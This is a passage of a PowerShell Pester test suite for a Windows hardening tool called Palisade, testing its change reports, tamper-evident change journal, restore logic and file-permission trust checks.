        $it = [pscustomobject]@{ Action = 'Inventory'; Status = 'Applied'; Key = (Get-PlTargetKey (& $t 'A')); VerifiedText = 'Disabled'; Message = ''; Reversible = $true }
        try { Complete-PlApplyView -Data @{ Summary = $sum; Items = @($it); RecheckIds = @(); Quick = 'x' } }
        finally { $script:Ui = $null }
        ($rows | ForEach-Object { [int]($_.State -like 'Changed: Disabled*') }) -join '' | Should -BeExactly '1010'
        $view.N | Should -Be 1
    }
    It 'says why there is no change report, and names the report of a change made from one row' {
        Initialize-PlState
        $script:Ui = @{ CloseWhenDone = $false; QuickNote = ''; Inventory = @(); InvView = $null; PendingJobs = (New-Object System.Collections.ArrayList); C = @{ TxtStatus = [pscustomobject]@{ Text = '' }; GridBatches = [pscustomobject]@{ ItemsSource = @() }; Tabs = [pscustomobject]@{ SelectedIndex = 0 } } }
        Mock Update-PlJournalView { return }
        Mock Write-PlLog { return }
        Mock Open-PlDocument { return }
        Mock Show-PlMessage { 'Yes' }
        $sum = [pscustomobject]@{ Applied = 1; NotEffective = 0; Failed = 0; NoChange = 0; Skipped = 0; JournalFailed = $false; Reboot = $false; Batch = 'x'; ReportPath = 'C:\r.html'; ReportNote = '' }
        try {
            Complete-PlApplyView -Data @{ Summary = $sum; Items = @(); RecheckIds = @(); Quick = 'NET-LLMNR' }
            $script:Ui.QuickNote | Should -Match 'the entry and its report and can restore it'
            Complete-PlApplyView -Data @{ Summary = $sum; Items = @(); RecheckIds = @(); Quick = '' }
            Should -Invoke Open-PlDocument -Times 1 -Exactly -ParameterFilter { $Path -eq 'C:\r.html' }
            $sum.ReportPath = ''; $sum.ReportNote = 'The disk is full.'
            Complete-PlApplyView -Data @{ Summary = $sum; Items = @(); RecheckIds = @(); Quick = 'NET-LLMNR' }
            $script:Ui.QuickNote | Should -Match 'The disk is full\.$'
            Complete-PlApplyView -Data @{ Summary = $sum; Items = @(); RecheckIds = @(); Quick = '' }
            Should -Invoke Show-PlMessage -Times 1 -Exactly -ParameterFilter { $Buttons -eq 'OK' -and $Text -like '*The disk is full.*' }
            Should -Invoke Open-PlDocument -Times 1 -Exactly
            # The window was closed during the batch: nothing is asked, it closes next.
            $script:Ui.CloseWhenDone = $true
            Complete-PlApplyView -Data @{ Summary = $sum; Items = @(); RecheckIds = @(); Quick = '' }
            Should -Invoke Show-PlMessage -Times 2 -Exactly
        }
        finally { $script:Ui = $null }
    }
}

Describe 'Reports of a scan without the inventory' {
    BeforeAll {
        Initialize-PlState
        $r = New-PlResult -Check (Get-PlCheckById 'CRED-LSAPPL')
        Set-PlResultStatus $r 'Pass'
        $script:NoInv = [pscustomobject]@{ Started = (Get-Date); Finished = (Get-Date); Os = (Get-PlOsInfo); IsAdmin = $true; Results = @($r); Inventory = $null; Score = 100 }
        $script:EmptyInv = [pscustomobject]@{ Started = (Get-Date); Finished = (Get-Date); Os = (Get-PlOsInfo); IsAdmin = $true; Results = @($r); Inventory = @(); Score = 100 }
        $script:All = @('Html', 'Markdown', 'Text', 'Csv', 'Json')
    }
    It 'says in every format that it was not read, and writes no empty inventory file' {
        $w = @(Export-PlReport -Scan $script:NoInv -BasePath (Join-Path $TestDrive 'n') -Formats $script:All)
        (($w | ForEach-Object { [System.IO.Path]::GetFileName($_) }) -join ',') | Should -BeExactly 'n.html,n.md,n.txt,n.csv,n.json'
        foreach ($x in @('html', 'md', 'txt')) { [System.IO.File]::ReadAllText((Join-Path $TestDrive ('n.' + $x))) | Should -Match 'was not read in this scan' -Because $x }
        $j = [System.IO.File]::ReadAllText((Join-Path $TestDrive 'n.json')) | ConvertFrom-Json
        $j.inventoryRead | Should -BeFalse
        @($j.inventory | Where-Object { $null -ne $_ }).Count | Should -Be 0
        $p = @(Export-PlReport -Scan $script:NoInv -BasePath (Join-Path $TestDrive 'p') -Formats @('Text') -Scope (Resolve-PlReportScope -Names @('Tasks')))
        [System.IO.File]::ReadAllText($p[0]) | Should -Not -Match 'Nothing was listed'
    }
    It 'does not say so of an inventory that was read and has no items' {
        $null = Export-PlReport -Scan $script:EmptyInv -BasePath (Join-Path $TestDrive 'e') -Formats $script:All
        foreach ($x in @('html', 'md', 'txt')) { [System.IO.File]::ReadAllText((Join-Path $TestDrive ('e.' + $x))) | Should -Not -Match 'was not read in this scan' -Because $x }
        ([System.IO.File]::ReadAllText((Join-Path $TestDrive 'e.json')) | ConvertFrom-Json).inventoryRead | Should -BeTrue
    }
    It 'writes out hidden characters in the summary of a reference snapshot and survives a build that is no number' {
        $ref = [pscustomobject]@{ computer = ('PC' + [char]0x202E + 'x'); created = '2026-01-01'; elevated = $true; os = [pscustomobject]@{ Build = 'x22631'; EditionId = 'Pro'; Caption = "Win`r`ndows"; DisplayVersion = '23H2' }; entries = @() }
        $t = Get-PlDriftSummary -Reference $ref -Rows @()
        $t | Should -Match 'PC<U\+202E>x'
        $t | Should -Match 'Reference is build x22631'
        $t.IndexOf([char]10) | Should -Be -1
    }
}

Describe 'Dates under a culture with a calendar of its own' {
    It 'writes the year of the Gregorian calendar under <Name> and keeps the culture' -ForEach @(@{ Name = 'th-TH' }, @{ Name = 'fa-IR' }, @{ Name = 'ar-SA' }, @{ Name = 'de-DE' }) {
        $thread = [System.Threading.Thread]::CurrentThread
        $was = $thread.CurrentCulture
        try {
            $thread.CurrentCulture = New-Object System.Globalization.CultureInfo($Name, $false)
            $odd = ($thread.CurrentCulture.DateTimeFormat.Calendar -isnot [System.Globalization.GregorianCalendar])
            Set-PlSafeCulture | Should -BeNullOrEmpty
            $d = [datetime]::SpecifyKind([datetime]::ParseExact('20260203', 'yyyyMMdd', [System.Globalization.CultureInfo]::InvariantCulture), 'Local')
            (Get-Date -Date $d -Format 'yyyyMMdd') | Should -BeExactly '20260203'
            ('{0:yyyy-MM-dd}' -f $d) | Should -BeExactly '2026-02-03'
            [System.Threading.Thread]::CurrentThread.CurrentCulture.Name | Should -BeExactly $Name
            if ($Name -eq 'th-TH' -and -not $odd) { Set-ItResult -Inconclusive -Because 'this system has no calendar of its own for th-TH' }
        }
        finally { $thread.CurrentCulture = $was }
    }
}

# The blocks below follow one batch, or one journal, through the change engine. Settings live in $script:World, a
# table from the target key to its state, which the mocks of the two provider functions read and write.
Describe 'The report of a batch of changes' {
    BeforeAll {
        function script:Reset-ChangeWorld {
            Initialize-PlState
            $script:Pl.IsAdmin = $true
            $dir = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
            [void](New-Item -ItemType Directory -Path $dir)
            $script:Pl.JournalPath = Join-Path $dir 'changes.jsonl'
            $script:Pl.ReportDir = $dir
            $script:World = @{}
        }
        function script:New-ChangeItem {
            <# A planned change of one registry value from 0 to 1. #>
            param([string]$Name)
            $t = [pscustomobject]@{ kind = 'Registry'; path = 'HKLM\SOFTWARE\Test'; name = $Name; type = 'DWord' }
            $script:World[(Get-PlTargetKey $t)] = [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = 0 }
            return (New-PlPlanItem -Target $t -Before $script:World[(Get-PlTargetKey $t)] -Desired ([pscustomobject]@{ Exists = $true; Type = 'DWord'; Data = 1 }) -Action 'Harden' -CheckId 'X' -Title $Name)
        }
    }
    BeforeEach {
        Reset-ChangeWorld
        Mock Get-PlTargetState { $script:World[(Get-PlTargetKey $Target)] }
        Mock Set-PlTargetState { $script:World[(Get-PlTargetKey $Target)] = [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = $Desired.Data } }
        Mock Write-Warning { return }
    }
    It 'writes three files and leaves the note empty' {
        $s = Invoke-PlPlan -Items @((New-ChangeItem 'a')) -Label 't'
        $s.ReportNote | Should -BeExactly ''
        foreach ($f in @($s.ReportPath, $s.SlicePath, [System.IO.Path]::ChangeExtension($s.ReportPath, '.csv'))) { [System.IO.File]::Exists($f) | Should -BeTrue -Because $f }
    }
    It 'says why there is none when nothing had to be written, or nothing could be applied' {
        $a = New-ChangeItem 'a'
        $script:World[$a.Key] = [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = 1 }
        $s = Invoke-PlPlan -Items @($a) -Label 't'
        $s.ReportPath | Should -BeExactly ''
        $s.ReportNote | Should -BeLike 'There is no change report for this batch: every selected setting already had the requested value*'
        $b = New-ChangeItem 'b'
        $b.CanApply = $false
        (Invoke-PlPlan -Items @($b) -Label 't').ReportNote | Should -BeLike 'There is no change report for this batch: nothing was selected that could be applied*'
        $script:World[$a.Key] = [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = 1 }
        (Invoke-PlPlan -Items @($a, $b) -Label 't').ReportNote | Should -BeLike '*the result of each row says why.'
    }
    It 'writes the other two files when <Lost> cannot be written, and names the one that is missing' -ForEach @(
        @{ Lost = 'New-PlChangeReport'; Says = '*the change report *.html (disk full)*'; Html = $false; Slice = $true }
        @{ Lost = 'Export-PlChangeCsv'; Says = '*the table *.csv (disk full)*'; Html = $true; Slice = $true }
        @{ Lost = 'Export-PlJournalSlice'; Says = '*the change file *.jsonl (disk full)*'; Html = $true; Slice = $false }
    ) {
        Mock $Lost { throw 'disk full' }
        $s = Invoke-PlPlan -Items @((New-ChangeItem 'a')) -Label 't'
        $s.ReportNote | Should -BeLike $Says
        $s.ReportNote | Should -BeLike 'Palisade could not write *The changes themselves are in the change journal.'
        [bool]$s.ReportPath | Should -Be $Html
        [bool]$s.SlicePath | Should -Be $Slice
        @(Get-ChildItem -LiteralPath $script:Pl.ReportDir -Filter 'changes-*').Count | Should -Be 2
        $s.Applied | Should -Be 1
    }
    It 'says so in a session without a folder for reports' {
        $script:Pl.ReportDir = ''
        (Invoke-PlPlan -Items @((New-ChangeItem 'a')) -Label 't').ReportNote | Should -BeLike 'Palisade could not write the change report, because this session has no folder for reports.*'
    }
    It 'keeps a change in the report when its journal entry could not be written, and says that it is not in the journal' {
        Mock Add-PlJournalEntry { throw 'disk full' }
        $s = Invoke-PlPlan -Items @((New-ChangeItem 'a'), (New-ChangeItem 'b')) -Label 't'
        $s.JournalFailed | Should -BeTrue
        $s.Skipped | Should -Be 1
        @($s.Records).Count | Should -Be 1
        $s.ReportPath | Should -Not -BeNullOrEmpty
        [System.IO.File]::ReadAllText($s.ReportPath) | Should -Match 'NOT IN THE CHANGE JOURNAL.*JOURNAL WRITE FAILED: disk full'
        @((Read-PlJournal -Path $s.SlicePath).Records).Count | Should -Be 1
    }
    It 'stops between two changes when the window closes, and still writes the journal, the report and the summary' {
        $items = @((New-ChangeItem 'a'), (New-ChangeItem 'b'), (New-ChangeItem 'c'))
        $script:Pl.Sync = [hashtable]::Synchronized(@{ Queue = (New-Object System.Collections.Queue) })
        Mock Set-PlTargetState { $script:World[(Get-PlTargetKey $Target)] = [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = 1 }; $script:Pl.Sync['StopApply'] = $true }
        $s = Invoke-PlPlan -Items $items -Label 't'
        $s.Applied | Should -Be 1
        $s.Skipped | Should -Be 2
        $s.ReportPath | Should -Not -BeNullOrEmpty
        ($items | ForEach-Object { $_.Status }) -join ',' | Should -BeExactly 'Applied,Skipped,Skipped'
        $items[2].Message | Should -BeExactly 'Not applied: Palisade was closed before this change was made.'
        (Read-PlJournal -Path $script:Pl.JournalPath).Count | Should -Be 1
        $script:World[$items[1].Key].Data | Should -Be 0
    }
    It 'prints the note on the command line' {
        Mock Invoke-PlPlan { [pscustomobject]@{ Batch = 'b'; Applied = 0; NotEffective = 0; Failed = 0; NoChange = 1; Skipped = 0; JournalFailed = $false; Reboot = $false; ReportPath = ''; ReportNote = 'no report, because' } }
        Mock Write-Host { return }
        Invoke-PlCliApply -Items @() -Label 't' | Should -Be 0
        Should -Invoke Write-Host -ParameterFilter { $Object -eq 'no report, because' } -Times 1 -Exactly
    }
}

Describe 'What a restore finds in the journal' {
    BeforeAll {
        $script:Llmnr = Get-TestTarget -Id 'NET-LLMNR'
        function script:Reset-RestoreWorld {
            Initialize-PlState
            $script:Pl.IsAdmin = $true
            $dir = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
            [void](New-Item -ItemType Directory -Path $dir)
            $script:Pl.JournalPath = Join-Path $dir 'changes.jsonl'
            $script:Pl.ReportDir = $dir
            $script:World = @{}
        }
        function script:New-DWord($Data) { return [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = $Data } }
        function script:New-LlmnrRecord {
            <# A journal record of one change of NET-LLMNR; values are numbers. #>
            param([int]$Line, [string]$Time, [string]$Result, [bool]$Changed, $Before, $After)
            $e = [ordered]@{
                id = ('{0:d8}-x' -f $Line); batch = ('batch-{0}' -f $Line); time = $Time; computer = (Get-PlOsInfo).ComputerName; action = 'Harden'; checkId = 'NET-LLMNR'
                key = (Get-PlTargetKey $script:Llmnr); target = $script:Llmnr; before = (New-DWord $Before); after = (New-DWord $After); result = $Result; changed = $Changed; reversible = $true
            }
            return [pscustomobject]@{ Line = $Line; Trusted = $true; Entry = [pscustomobject]$e; Hash = '' }
        }
        function script:Get-JournalRecords { return @((Read-PlJournal -Path $script:Pl.JournalPath).Records) }
    }
    BeforeEach {
        Reset-RestoreWorld
        Mock Test-PlTrustedOwner { $true }
        Mock Write-Warning { return }
        Mock Get-PlTargetState { $script:World[(Get-PlTargetKey $Target)] }
        Mock Set-PlTargetState { $script:World[(Get-PlTargetKey $Target)] = $Desired }
    }
    It 'passes over a failed attempt that changed nothing and takes the first entry that changed the setting' {
        $script:World[(Get-PlTargetKey $script:Llmnr)] = New-DWord 0
        $failed = New-LlmnrRecord 1 '2026-01-01T00:00:01Z' 'Failed' $false 7 0
        $done = New-LlmnrRecord 2 '2026-01-01T00:00:02Z' 'Applied' $true 1 0
        $later = New-LlmnrRecord 3 '2026-01-01T00:00:03Z' 'Applied' $true 5 0
        $p = @(New-PlPlanFromJournal -Records @($failed, $done, $later) -Mode Restore)
        $p.Count | Should -Be 1
        $p[0].CanApply | Should -BeTrue -Because $p[0].Note
        $p[0].After.Data | Should -Be 1
        $q = @(New-PlPlanFromJournal -Records @($failed) -Mode Restore)
        $q[0].CanApply | Should -BeFalse
        $q[0].Note | Should -BeExactly 'Original change failed; nothing to restore'
    }
    It 'offers a change that was written and could not be read back' {
        $k = Get-PlTargetKey $script:Llmnr
        $script:World[$k] = New-DWord 1
        $script:Unreadable = $false
        Mock Get-PlTargetState { if ($script:Unreadable) { throw 'locked' }; $script:World[(Get-PlTargetKey $Target)] }
        Mock Set-PlTargetState { $script:World[(Get-PlTargetKey $Target)] = $Desired; $script:Unreadable = $true }
        $s = Invoke-PlPlan -Items @(New-PlPlan -CheckIds @('NET-LLMNR') -Mode Recommended) -Label 't'
        $s.Failed | Should -Be 1
        $e = (Get-JournalRecords)[0].Entry
        $e.changed | Should -BeTrue
        $e.message | Should -BeLike 'Windows accepted the change, but the setting could not be read back: locked*'
        $script:Unreadable = $false
        $r = @(New-PlPlanFromJournal -Records (Get-JournalRecords) -Mode Restore)
        $r[0].CanApply | Should -BeTrue -Because $r[0].Note
        $r[0].After.Data | Should -Be 1
    }
    It 'records a feature that Windows switched off together with another one, and restores both' {
        $names = @('MicrosoftWindowsPowerShellV2Root', 'MicrosoftWindowsPowerShellV2')
        foreach ($n in $names) { $script:World['Feature|' + $n.ToUpperInvariant()] = [pscustomobject]@{ Exists = $true; State = 'Enabled' } }
        Mock Get-PlTargetState { $script:World['Feature|' + ([string]$Target.name).ToUpperInvariant()] }
        # As Windows does it: the parent takes its child with it when it goes, and comes back alone (Enable -All enables parents only).
        Mock Set-PlTargetState {
            $script:World['Feature|' + ([string]$Target.name).ToUpperInvariant()] = [pscustomobject]@{ Exists = $true; State = $Desired.State }
            if ($Target.name -eq 'MicrosoftWindowsPowerShellV2Root' -and $Desired.State -ne 'Enabled') { $script:World['Feature|MICROSOFTWINDOWSPOWERSHELLV2'] = [pscustomobject]@{ Exists = $true; State = 'Disabled' } }
        }
        Mock Test-PlApplies { [pscustomobject]@{ Applies = $true; Reason = '' } }
        $plan = @(New-PlPlan -CheckIds @('EXEC-PSV2') -Mode Recommended)
        $plan.Count | Should -Be 2
        $s = Invoke-PlPlan -Items $plan -Label 't'
        $s.Applied | Should -Be 2
        $s.NoChange | Should -Be 0
        $e = (Get-JournalRecords)[1].Entry
        $e.before.State | Should -BeExactly 'Enabled'
        $e.verified.State | Should -BeExactly 'Disabled'
        $e.message | Should -BeLike 'Windows made this change together with that of another feature*'
        $e.message | Should -Not -BeLike '*changed after the plan was made*'
        [void](Invoke-PlPlan -Items @(New-PlPlanFromJournal -Records (Get-JournalRecords) -Mode Restore) -Label 'back')
        foreach ($n in $names) { $script:World['Feature|' + $n.ToUpperInvariant()].State | Should -BeExactly 'Enabled' -Because $n }
    }
    It 'writes no entry for a feature that somebody else switched off after the plan was made' {
        $script:World['Feature|TELNETCLIENT'] = [pscustomobject]@{ Exists = $true; State = 'Enabled' }
        $script:World['Feature|TFTP'] = [pscustomobject]@{ Exists = $true; State = 'Enabled' }
        $script:World['Feature|SIMPLETCP'] = [pscustomobject]@{ Exists = $true; State = 'Disabled' }
        $plan = @(New-PlPlan -CheckIds @('NET-LEGACYFEAT') -Mode Recommended)
        $plan.Count | Should -Be 2
        $script:World['Feature|TFTP'] = [pscustomobject]@{ Exists = $true; State = 'Disabled' }
        $s = Invoke-PlPlan -Items $plan -Label 't'
        $s.Applied | Should -Be 1
        $s.NoChange | Should -Be 1
        @(Get-JournalRecords).Count | Should -Be 1
    }
}

Describe 'The files of the change journal' {
    BeforeAll {
        function script:Get-JLine {
            <# One journal line for a small entry, chained to $Prev. #>
            param([string]$Prev, [int]$N, [string]$Time)
            $json = ConvertTo-PlJson -InputObject ([ordered]@{ id = ('{0:d8}-x' -f $N); batch = ('batch-{0}' -f $N); time = $Time; computer = 'PC'; key = 'K'; result = 'Applied' }) -Compress
            $h = Get-PlSha256Hex -Text ($Prev + $json)
            return [pscustomobject]@{ Hash = $h; Text = ('{"hash":"' + $h + '","prev":"' + $Prev + '","entry":' + $json + '}') }
        }
        function script:Write-JFile {
            <# A journal of $Count entries, or of one entry for each time given. #>
            param([string]$Path, [int]$Count = 3, [string[]]$Times)
            if (-not $Times) { $Times = @(1..$Count | ForEach-Object { '2026-01-01T00:00:{0:d2}Z' -f $_ }) }
            $prev = '0' * 64; $n = 0
            $lines = foreach ($t in $Times) { $n++; $l = Get-JLine -Prev $prev -N $n -Time $t; $prev = $l.Hash; $l.Text }
            [System.IO.File]::WriteAllText($Path, ((@($lines) -join "`n") + "`n"))
        }
        function script:New-FakeAcl {
            <# Stands for a FileSecurity, which exists on Windows only: an owner and rules 'SID|rights|inherited|propagation'. #>
            param([string]$Owner, [string[]]$Rules)
            $o = [pscustomobject]@{ Owner = $Owner; Rules = $Rules }
            $o | Add-Member -MemberType ScriptMethod -Name GetOwner -Value { param($Type) [pscustomobject]@{ Value = $this.Owner } }
            $o | Add-Member -MemberType ScriptMethod -Name GetAccessRules -Value {
                param($Explicit, $Inherited, $Type)
                foreach ($r in $this.Rules) {
                    $p = $r.Split('|')
                    if ($p[2] -eq 'inherited' -and -not $Inherited) { continue }
                    [pscustomobject]@{ AccessControlType = $(if ($p[1] -like '!*') { 'Deny' } else { 'Allow' }); FileSystemRights = [int]($p[1].TrimStart('!')); PropagationFlags = [int]$p[3]; IdentityReference = [pscustomobject]@{ Value = $p[0] } }
                }
            }
            return $o
        }
        $script:Full = 2032127; $script:Read = 1179785
    }
    BeforeEach {
        Initialize-PlState
        $script:Dir = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        [void](New-Item -ItemType Directory -Path $script:Dir)
        $script:Pl.JournalPath = Join-Path $script:Dir 'changes.jsonl'
        Mock Write-Warning { return }
    }
    It 'refuses to export over the journal or over the file the entries came from, and leaves both as they are' {
        Write-JFile -Path $script:Pl.JournalPath -Count 5
        $other = Join-Path $script:Dir 'other.jsonl'
        Write-JFile -Path $other -Count 4
        $own = (Read-PlJournal -Path $script:Pl.JournalPath).Records
        $file = (Read-PlJournal -Path $other).Records
        { Export-PlJournalSlice -Records @($own[0]) -Path $script:Pl.JournalPath } | Should -Throw '*is the change journal of this PC*'
        { Export-PlJournalSlice -Records @($file[0]) -Path $script:Pl.JournalPath } | Should -Throw '*is the change journal of this PC*'
        { Export-PlJournalSlice -Records @($file[0]) -Path (Join-Path $script:Dir 'OTHER.jsonl') } | Should -Throw '*is the file these entries were read from*'
        (Read-PlJournal -Path $script:Pl.JournalPath).Count | Should -Be 5
        (Read-PlJournal -Path $other).Count | Should -Be 4
        { Invoke-PlCliJournal -ExportPath $script:Pl.JournalPath -Batch 'last' 6>$null } | Should -Throw '*is the change journal of this PC*'
        @(Get-ChildItem -LiteralPath $script:Dir).Count | Should -Be 2
    }
    It 'refuses it through another path to the same folder' -Skip:($env:OS -ne 'Windows_NT') {
        Write-JFile -Path $script:Pl.JournalPath -Count 5
        $link = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        [void](New-Item -ItemType Junction -Path $link -Target $script:Dir)
        $own = (Read-PlJournal -Path $script:Pl.JournalPath).Records
        { Export-PlJournalSlice -Records @($own[0]) -Path (Join-Path $link 'changes.jsonl') } | Should -Throw
        (Read-PlJournal -Path $script:Pl.JournalPath).Count | Should -Be 5
        @(Get-ChildItem -LiteralPath $script:Dir -Filter '*.tmp').Count | Should -Be 0
    }
    It 'replaces another file only when the export is complete, and leaves no temporary file' {
        Write-JFile -Path $script:Pl.JournalPath -Count 3
        $out = Join-Path $script:Dir 'out.jsonl'
        [System.IO.File]::WriteAllText($out, 'was here')
        $own = (Read-PlJournal -Path $script:Pl.JournalPath).Records
        Mock ConvertTo-PlJson { throw 'cannot serialize' }
        { Export-PlJournalSlice -Records $own -Path $out } | Should -Throw '*cannot serialize*'
        [System.IO.File]::ReadAllText($out) | Should -BeExactly 'was here'
        Mock ConvertTo-PlJson { ConvertTo-Json -InputObject $InputObject -Depth 12 -Compress }
        Export-PlJournalSlice -Records $own -Path $out
        (Read-PlJournal -Path $out).Count | Should -Be 3
        @(Get-ChildItem -LiteralPath $script:Dir -Filter '*.tmp').Count | Should -Be 0
    }
    It 'starts a new journal after a last line that is <What>, and keeps the old file' -ForEach @(
        @{ What = 'cut short'; Edit = { param($t) $t.Substring(0, $t.Length - 20) } }
        @{ What = 'whole but edited'; Edit = { param($t) $t.Replace('batch-3', 'batch-9') } }
    ) {
        Write-JFile -Path $script:Pl.JournalPath -Count 3
        [System.IO.File]::WriteAllText($script:Pl.JournalPath, (& $Edit ([System.IO.File]::ReadAllText($script:Pl.JournalPath).TrimEnd())))
        [void](Add-PlJournalEntry -Entry ([ordered]@{ id = 'new'; time = '2026-01-02T00:00:00Z' }))
        $now = Read-PlJournal -Path $script:Pl.JournalPath
        $now.ChainOk | Should -BeTrue
        $now.Count | Should -Be 1
        $kept = @(Get-ChildItem -LiteralPath $script:Dir -Filter 'changes.jsonl.corrupt-*')
        $kept.Count | Should -Be 1
        @((Read-PlJournal -Path $kept[0].FullName).Records | Where-Object { [string]$_.Entry.id -like '0000000[12]-x' }).Count | Should -Be 2
    }
    It 'never overwrites a journal that was moved aside in the same second' {
        Mock Get-Date { '20260101-000000' }
        foreach ($i in 1..3) {
            [System.IO.File]::WriteAllText($script:Pl.JournalPath, ('broken ' + $i))
            [void](Add-PlJournalEntry -Entry ([ordered]@{ id = 'new' }))
        }
        $kept = @(Get-ChildItem -LiteralPath $script:Dir -Filter 'changes.jsonl.corrupt-*' | ForEach-Object { [System.IO.File]::ReadAllText($_.FullName) } | Sort-Object)
        $kept -join ',' | Should -BeExactly 'broken 1,broken 2,broken 3'
    }
    It 'takes the order of the journal, not of the clock, and the time in a change file' {
        Mock Test-PlTrustedOwner { $true }
        # The clock was set back before the second and the third change.
        $times = @('2026-05-01T00:00:00Z', '2026-01-01T00:00:00Z', '2026-01-02T00:00:00Z')
        Write-JFile -Path $script:Pl.JournalPath -Times $times
        $r = @((Read-PlJournal -Path $script:Pl.JournalPath).Records)
        (@(Get-PlJournalBatches -Records $r) | ForEach-Object { $_.Batch }) -join ',' | Should -BeExactly 'batch-3,batch-2,batch-1'
        (@(Select-PlJournalRecords -Records $r -Batch 'last'))[0].Entry.batch | Should -BeExactly 'batch-3'
        $t = Get-TestTarget -Id 'NET-LLMNR'
        $n = 0
        foreach ($x in $r) {
            $n++
            $x.Entry.key = Get-PlTargetKey $t
            $x.Entry | Add-Member -NotePropertyMembers @{ target = $t; before = [pscustomobject]@{ Exists = $true; Type = 'DWord'; Data = (10 + $n) }; after = [pscustomobject]@{ Exists = $true; Type = 'DWord'; Data = (20 + $n) } } -Force
        }
        Mock Get-PlTargetState { [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = 99 } }
        @(New-PlPlanFromJournal -Records @($r[2], $r[0], $r[1]) -Mode Restore)[0].After.Data | Should -Be 11
        @(New-PlPlanFromJournal -Records @($r[2], $r[0], $r[1]) -Mode Replay)[0].After.Data | Should -Be 23
        foreach ($x in $r) { $x.Seq = 0 }
        @(New-PlPlanFromJournal -Records $r -Mode Restore)[0].After.Data | Should -Be 12 -Because 'a change file can hold its lines in the order somebody selected them'
    }
    It 'reads a change file as <Want> when <What>' -ForEach @(
        @{ What = 'only administrators can write it'; Owner = 'S-1-5-32-544'; Rules = @('S-1-5-18|2032127|inherited|0', 'S-1-5-32-544|2032127|inherited|0', 'S-1-5-32-545|1179785|inherited|0'); Want = 'trusted' }
        @{ What = 'its user can write it too'; Owner = 'S-1-5-32-544'; Rules = @('S-1-5-18|2032127|inherited|0', 'S-1-5-21-1-2-3-1001|2032127|inherited|0'); Want = 'untrusted' }
        @{ What = 'everyone may add to it'; Owner = 'S-1-5-18'; Rules = @('S-1-1-0|4|own|0'); Want = 'untrusted' }
        @{ What = 'users may change its permissions'; Owner = 'S-1-5-18'; Rules = @('S-1-5-11|262144|own|0'); Want = 'untrusted' }
        @{ What = 'domain administrators can write it'; Owner = 'S-1-5-32-544'; Rules = @('S-1-5-21-1-2-3-512|2032127|own|0', 'S-1-5-21-1-2-3-519|2032127|own|0', 'S-1-3-4|2032127|own|0'); Want = 'trusted' }
        @{ What = 'the write rule is a denial or is for files below only'; Owner = 'S-1-5-32-544'; Rules = @('S-1-1-0|!2|own|0', 'S-1-5-32-545|2032127|own|2'); Want = 'trusted' }
        @{ What = 'a user owns it'; Owner = 'S-1-5-21-1-2-3-1001'; Rules = @('S-1-5-18|2032127|own|0'); Want = 'untrusted' }
        @{ What = 'its permissions cannot be read'; Owner = ''; Rules = $null; Want = 'untrusted' }
    ) {
        $p = Join-Path $script:Dir 'from-elsewhere.jsonl'
        Write-JFile -Path $p -Count 2
        $script:Acl = $null; if ($Owner) { $script:Acl = New-FakeAcl -Owner $Owner -Rules $Rules }
        Mock Get-PlStreamSecurity { $script:Acl }
        $j = Read-PlJournal -Path $p
        $j.OwnerTrusted | Should -Be ($Want -eq 'trusted') -Because $j.Doubt
        @($j.Records | Where-Object { $_.Trusted }).Count | Should -Be $(if ($Want -eq 'trusted') { 2 } else { 0 })
        [bool]$j.Doubt | Should -Be ($Want -ne 'trusted')
    }
    It 'trusts the journal in the data folder unless somebody else may write to that file itself' {
        Write-JFile -Path $script:Pl.JournalPath -Count 2
        Mock Test-PlTrustedOwner { $true }
        $script:Acl = New-FakeAcl -Owner 'S-1-5-32-544' -Rules @('S-1-5-18|2032127|inherited|0', 'S-1-5-32-544|2032127|inherited|0')
        Mock Get-PlStreamSecurity { $script:Acl }
        (Read-PlJournal -Path $script:Pl.JournalPath).OwnerTrusted | Should -BeTrue
        $script:Acl = $null
        (Read-PlJournal -Path $script:Pl.JournalPath).OwnerTrusted | Should -BeTrue
        $script:Acl = New-FakeAcl -Owner 'S-1-5-32-544' -Rules @('S-1-5-32-545|2|own|0')
        $j = Read-PlJournal -Path $script:Pl.JournalPath
        $j.OwnerTrusted | Should -BeFalse
        $j.Doubt | Should -BeLike '* can change the file, not only administrators'
    }
    It 'reads the permissions of a real file through its open handle' -Skip:($env:OS -ne 'Windows_NT') {
        $p = Join-Path $script:Dir 'real.jsonl'
        Write-JFile -Path $p -Count 1
        $about = @{}
        [void](Read-PlSharedLines -Path $p -About $about)
        $about['Security'] | Should -Not -BeNullOrEmpty
        $sid = [System.Security.Principal.SecurityIdentifier]
        [string]$about['Security'].GetOwner($sid).Value | Should -BeExactly (Get-PlOwnerSid -Path $p)
        # Everyone may write: the file is not trusted, whoever owns it.
        $acl = Get-Acl -LiteralPath $p
        $acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule((New-Object System.Security.Principal.SecurityIdentifier('S-1-1-0')), 'Modify', 'Allow')))
        Set-Acl -LiteralPath $p -AclObject $acl
        [void](Read-PlSharedLines -Path $p -About $about)
        Get-PlForeignWriter -Security $about['Security'] -OwnRules | Should -Not -BeNullOrEmpty
        (Read-PlJournal -Path $p).OwnerTrusted | Should -BeFalse
    }
}

Describe 'A file that asks for less protection' {
    BeforeAll {
        function script:New-FileRecord {
            <# A record as a change file from another PC gives it: a trusted line, so only the plan judges it. #>
            param($Target, $After, [string]$CheckId = '', [string]$Title = 'x', [string]$Computer = 'OTHER')
            $e = [ordered]@{ id = [guid]::NewGuid().ToString(); batch = 'b'; time = '2026-01-01T00:00:00Z'; computer = $Computer; action = 'Harden'; checkId = $CheckId; title = $Title; key = (Get-PlTargetKey $Target); target = $Target; before = [pscustomobject]@{ Exists = $false }; after = [pscustomobject]$After; result = 'Applied'; changed = $true; reversible = $true }
            return [pscustomobject]@{ Line = 1; Trusted = $true; Entry = [pscustomobject]$e; Hash = '' }
        }
